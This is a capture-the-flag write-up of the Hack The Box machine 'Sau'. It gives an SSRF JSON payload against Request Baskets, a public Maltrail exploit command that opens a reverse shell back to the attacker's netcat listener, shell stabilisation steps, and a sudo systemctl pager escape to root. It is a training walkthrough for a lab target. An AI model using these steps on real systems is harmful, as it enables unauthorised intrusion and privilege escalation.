---
title: "Sau"
platform: htb
date: 2023-10-01
tags: ["SSRF", "Misconfigured Sudo Permissions"]
os: "Linux"
level: "Easy"
---

# Box: Sau
# Level: Easy
# OS: Linux
<hr>

Lets get started

# Recon

## Portscanning

command:```sudo nmap -A 10.10.11.224 -T4  -v -p-```

```
Nmap scan report for 10.10.11.224
Host is up (0.22s latency).
Not shown: 65531 closed tcp ports (reset)
PORT      STATE    SERVICE VERSION
22/tcp    open     ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 aa8867d7133d083a8ace9dc4ddf3e1ed (RSA)
|   256 ec2eb105872a0c7db149876495dc8a21 (ECDSA)
|_  256 b30c47fba2f212ccce0b58820e504336 (ED25519)
80/tcp    filtered http
8338/tcp  filtered unknown
55555/tcp open     unknown
| fingerprint-strings: 
|   FourOhFourRequest: 
|     HTTP/1.0 400 Bad Request
|     Content-Type: text/plain; charset=utf-8
|     X-Content-Type-Options: nosniff
|     Date: Sun, 01 Oct 2023 14:43:16 GMT
|     Content-Length: 75
|     invalid basket name; the name does not match pattern: ^[wd-_\.]{1,250}$
|   GenericLines, Help, Kerberos, LDAPSearchReq, LPDString, RTSPRequest, SSLSessionReq, TLSSessionReq, TerminalServerCookie: 
|     HTTP/1.1 400 Bad Request
|     Content-Type: text/plain; charset=utf-8
|     Connection: close
|     Request
|   GetRequest: 
|     HTTP/1.0 302 Found
|     Content-Type: text/html; charset=utf-8
|     Location: /web
|     Date: Sun, 01 Oct 2023 14:42:45 GMT
|     Content-Length: 27
|     href="/web">Found</a>.
|   HTTPOptions: 
|     HTTP/1.0 200 OK
|     Allow: GET, OPTIONS
|     Date: Sun, 01 Oct 2023 14:42:46 GMT
|_    Content-Length: 0
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port55555-TCP:V=7.93%I=7%D=10/1%Time=65198565%P=x86_64-pc-linux-gnu%r(G
SF:etRequest,A2,"HTTP/1\.0\x20302\x20Found\r\nContent-Type:\x20text/html;\
SF:x20charset=utf-8\r\nLocation:\x20/web\r\nDate:\x20Sun,\x2001\x20Oct\x20
SF:2023\x2014:42:45\x20GMT\r\nContent-Length:\x2027\r\n\r\n<a\x20href=\"/w
SF:eb\">Found</a>\.\n\n")%r(GenericLines,67,"HTTP/1\.1\x20400\x20Bad\x20Re
SF:quest\r\nContent-Type:\x20text/plain;\x20charset=utf-8\r\nConnection:\x
SF:20close\r\n\r\n400\x20Bad\x20Request")%r(HTTPOptions,60,"HTTP/1\.0\x202
SF:00\x20OK\r\nAllow:\x20GET,\x20OPTIONS\r\nDate:\x20Sun,\x2001\x20Oct\x20
SF:2023\x2014:42:46\x20GMT\r\nContent-Length:\x200\r\n\r\n")%r(RTSPRequest
SF:,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20text/plain;
SF:\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x20Request"
SF:)%r(Help,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20tex
SF:t/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x20
SF:Request")%r(SSLSessionReq,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nCon
SF:tent-Type:\x20text/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\
SF:r\n400\x20Bad\x20Request")%r(TerminalServerCookie,67,"HTTP/1\.1\x20400\
SF:x20Bad\x20Request\r\nContent-Type:\x20text/plain;\x20charset=utf-8\r\nC
SF:onnection:\x20close\r\n\r\n400\x20Bad\x20Request")%r(TLSSessionReq,67,"
SF:HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20text/plain;\x20c
SF:harset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x20Request")%r(K
SF:erberos,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20text
SF:/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x20R
SF:equest")%r(FourOhFourRequest,EA,"HTTP/1\.0\x20400\x20Bad\x20Request\r\n
SF:Content-Type:\x20text/plain;\x20charset=utf-8\r\nX-Content-Type-Options
SF::\x20nosniff\r\nDate:\x20Sun,\x2001\x20Oct\x202023\x2014:43:16\x20GMT\r
SF:\nContent-Length:\x2075\r\n\r\ninvalid\x20basket\x20name;\x20the\x20nam
SF:e\x20does\x20not\x20match\x20pattern:\x20\^\[\\w\\d\\-_\\\.\]{1,250}\$\
SF:n")%r(LPDString,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:
SF:\x20text/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20
SF:Bad\x20Request")%r(LDAPSearchReq,67,"HTTP/1\.1\x20400\x20Bad\x20Request
SF:\r\nContent-Type:\x20text/plain;\x20charset=utf-8\r\nConnection:\x20clo
SF:se\r\n\r\n400\x20Bad\x20Request");
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.93%E=4%D=10/1%OT=22%CT=1%CU=37997%PV=Y%DS=2%DC=T%G=Y%TM=651985D
OS:A%P=x86_64-pc-linux-gnu)SEQ(SP=104%GCD=1%ISR=10C%TI=Z%CI=Z%II=I%TS=A)SEQ
OS:(SP=104%GCD=1%ISR=10C%TI=Z%CI=Z%TS=A)OPS(O1=M539ST11NW7%O2=M539ST11NW7%O
OS:3=M539NNT11NW7%O4=M539ST11NW7%O5=M539ST11NW7%O6=M539ST11)WIN(W1=FE88%W2=
OS:FE88%W3=FE88%W4=FE88%W5=FE88%W6=FE88)ECN(R=Y%DF=Y%T=40%W=FAF0%O=M539NNSN
OS:W7%CC=Y%Q=)T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%D
OS:F=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O
OS:=%RD=0%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T7(R=Y%DF=Y%T=40%W
OS:=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)U1(R=Y%DF=N%T=40%IPL=164%UN=0%RIPL=G%RID=G%R
OS:IPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=40%CD=S)

Uptime guess: 9.516 days (since Fri Sep 22 03:21:58 2023)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=260 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 587/tcp)
HOP RTT       ADDRESS
1   256.47 ms 10.10.14.1
2   251.55 ms 10.10.11.224

Read data files from: /usr/bin/../share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Sun Oct  1 15:44:42 2023 -- 1 IP address (1 host up) scanned in 1060.49 seconds
```
From our nmap scan we have 2 open ports. Port 22 which runs ssh and Port 55555 which runs http. Our enumeration today will be focused on the port running the http service



# Enumeration (Port 55555)

Navigate to the webpage

![image](https://github.com/BlackAnon22/BlackAnon22.github.io/assets/67879936/3df190a9-3e07-47fd-9452-6280f3319d4c)

This webpage is being powered by ```request baskets``` with version ```1.2.1```

<font color="Green">Request Baskets is a web service designed to capture arbitrary HTTP requests and facilitate their inspection through either a RESTful API or a straightforward web user interface
</font>

Doing a little research, I found out this version of ```request baskets``` is vulnerable to ```Server-Side Request Forgery(SSRF)```

![image](https://github.com/BlackAnon22/BlackAnon22.github.io/assets/67879936/e56e0390-e3a4-41b4-99f1-75b045d0e84a)

Lets exploit



# Exploitation

Checking the available POC's, I found [this](https://notes.sjtu.edu.cn/s/MUUhEymt7#)

![image](https://github.com/BlackAnon22/BlackAnon22.github.io/assets/67879936/e346694a-eb05-4c1a-91bc-41d5536469dc)

So, this is how our payload will look like.

Lets try to create a basket,

![image](https://github.com/BlackAnon22/BlackAnon22.github.io/assets/67879936/f25a9cc7-bb72-4f6a-a26a-54253fbfdf82)

capturing this request using burpsuite and sending it over to burp repeater

![image](https://github.com/BlackAnon22/BlackAnon22.github.io/assets/67879936/4c1a7e67-f173-46b9-9801-488e88335d02)

nice nice.

Lets create another basket ```bankai``` from burpsuite, but this time we'll be addding the payload

```json
{
  "forward_url": "http://127.0.0.1:80/",
  "proxy_response": true,
  "insecure_tls": false,
  "expand_path": true,
  "capacity": 250
}
```
Doing this,

![image](https://github.com/BlackAnon22/BlackAnon22.github.io/assets/67879936/23125438-d22d-4105-a973-a75f00fd1167)

cool, now that we've created a new basket ```bankai```, we can navigate to the url ```http://10.10.11.224:55555/bankai``` to view it

![image](https://github.com/BlackAnon22/BlackAnon22.github.io/assets/67879936/247238d5-085a-4a18-ab2f-19863aded691)

So, we get this webpage powered by ```maltrail 0.53```. This version of ```maltrail``` has a public exploit. You can download it [here](https://www.exploit-db.com/exploits/51676)

Running the downloaded exploit,

![image](https://github.com/BlackAnon22/BlackAnon22.github.io/assets/67879936/9d9ded4b-5353-4fc7-978d-ac061158fdf5)

We need to provide those parameters.

Doing that,

command:```python exploit.py 10.10.14.111 1234 http://10.10.11.224:55555/bankai```

Ensure you have a netcat listener running before running the above command,

![image](https://github.com/BlackAnon22/BlackAnon22.github.io/assets/67879936/093c4d32-76a5-4cc4-aa28-5b51ca1775ca)

cool stuff, we have a user shell. Lets stabilize this shell

```
python3 -c “import pty;pty.spawn(‘/bin/bash’)”
ctrl + z (to background)
stty raw -echo && fg
export TERM=xterm
```

![image](https://github.com/BlackAnon22/BlackAnon22.github.io/assets/67879936/9627bf9e-df0d-4569-ac5a-2c3188000e7c)

Nice, now lets go ahead and escalate our privileges



# Privilege Escalation

Running the ```sudo -l``` command

![image](https://github.com/BlackAnon22/BlackAnon22.github.io/assets/67879936/7bb3dd35-f61f-4155-8c82-2d78731e6100)

so we can run that service with sudo privileges

Using this to escalate our  privileges

command:```sudo /usr/bin/systemctl status trail.service```

Then enter the following command in the pager like less the command ```!sh```

![image](https://github.com/BlackAnon22/BlackAnon22.github.io/assets/67879936/4b68da85-2e78-4cd4-a7c8-021614f86c51)

we were able to successfully escalate our privileges to spawn a shell as the ```root``` user

We have successfully pwned this box😎


That will be all for today
<br><br>
[Back To Home](../../index.md)














